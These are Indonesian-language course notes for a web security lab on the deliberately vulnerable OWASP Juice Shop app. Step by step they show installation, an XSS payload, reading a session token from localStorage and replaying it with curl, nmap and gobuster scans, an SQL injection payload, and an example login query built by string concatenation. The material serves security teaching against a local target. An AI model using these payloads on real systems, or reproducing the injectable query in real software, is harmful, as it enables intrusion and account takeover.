# Studi Kasus Bab 1

## Instalasi

```bash
git clone https://github.com/juice-shop/juice-shop.git
cd juice-shop
npm install
npm start
```

## XSS

```html
<img src="x" onerror="alert(1)" />
```

# Studi Kasus Bab 2

## Ekstrak Token

```javascript
let token = localStorage.getItem(‘token’);
console.log(token);
```

## Penggunaan Token

```bash
curl -X GET http://localhost:3000/rest/basket/1 \
 -H "Authorization: Bearer <TOKEN>"
```

# Studi Kasus Bab 3

## Nmap

```bash
nmap -sV -sC -p 3000 127.0.0.1
```

## Gobuster

```bash
sudo apt install dirb
gobuster dir \
 -u http://127.0.0.1:3000 \
 -w /usr/share/dirb/wordlists/common.txt \
 --exclude-length 75002
```

# Studi Kasus Bab 4

## Audit

```bash
cd juice-shop
npm audit
```

# Studi Kasus Bab 5

## Payload SQLi

```bash
curl -G "http://localhost:3000/rest/products/search" \
 --data-urlencode "q=test')) OR 1=1--"
```

# Studi Kasus Bab 6

## Asumsi Kasaran Kode

```javascript
let query =
  "SELECT \* FROM Users WHERE email = '" +
  req.body.email +
  "' AND password = '" +
  req.body.password +
  " ' ";
db.sequelize.query(query);
```
